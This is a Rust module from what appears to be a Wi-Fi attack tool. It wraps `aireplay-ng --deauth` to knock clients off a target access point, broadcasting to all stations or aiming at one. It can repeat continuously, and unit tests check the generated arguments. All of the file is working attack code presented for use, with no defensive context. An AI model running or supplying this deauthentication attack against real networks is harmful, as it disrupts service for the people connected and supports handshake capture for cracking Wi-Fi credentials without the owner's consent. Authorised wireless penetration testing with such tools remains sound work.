//! Deauthentication: knock clients off a target to force a reconnect.
//!
//! Hybrid wrapper over `aireplay-ng --deauth`. The argv builder is pure and
//! unit-tested; the spawning is not.

use anyhow::Result;

use crate::process;

/// Send `count` deauth bursts at `bssid` (0 = continuous). When `client` is set,
/// target that one station; otherwise broadcast to all clients.
pub fn run(iface: &str, bssid: &str, client: Option<&str>, count: u32) -> Result<String> {
    process::run_streaming("aireplay-ng", &argv(iface, bssid, client, count))
}

fn argv(iface: &str, bssid: &str, client: Option<&str>, count: u32) -> Vec<String> {
    let mut args = vec![
        "--deauth".to_string(),
        count.to_string(),
        "-a".to_string(),
        bssid.to_string(),
    ];
    if let Some(c) = client {
        args.push("-c".to_string());
        args.push(c.to_string());
    }
    args.push(iface.to_string());
    args
}

#[cfg(test)]
mod tests {
    use super::*;

    const BSSID: &str = "AA:BB:CC:DD:EE:01"; // sanitizer:allow (fake)
    const CLIENT: &str = "11:22:33:44:55:66"; // sanitizer:allow (fake)

    #[test]
    fn broadcast_deauth() {
        assert_eq!(
            argv("mon0", BSSID, None, 15),
            ["--deauth", "15", "-a", BSSID, "mon0"]
        );
    }

    #[test]
    fn targeted_deauth() {
        assert_eq!(
            argv("mon0", BSSID, Some(CLIENT), 0),
            ["--deauth", "0", "-a", BSSID, "-c", CLIENT, "mon0"]
        );
    }
}
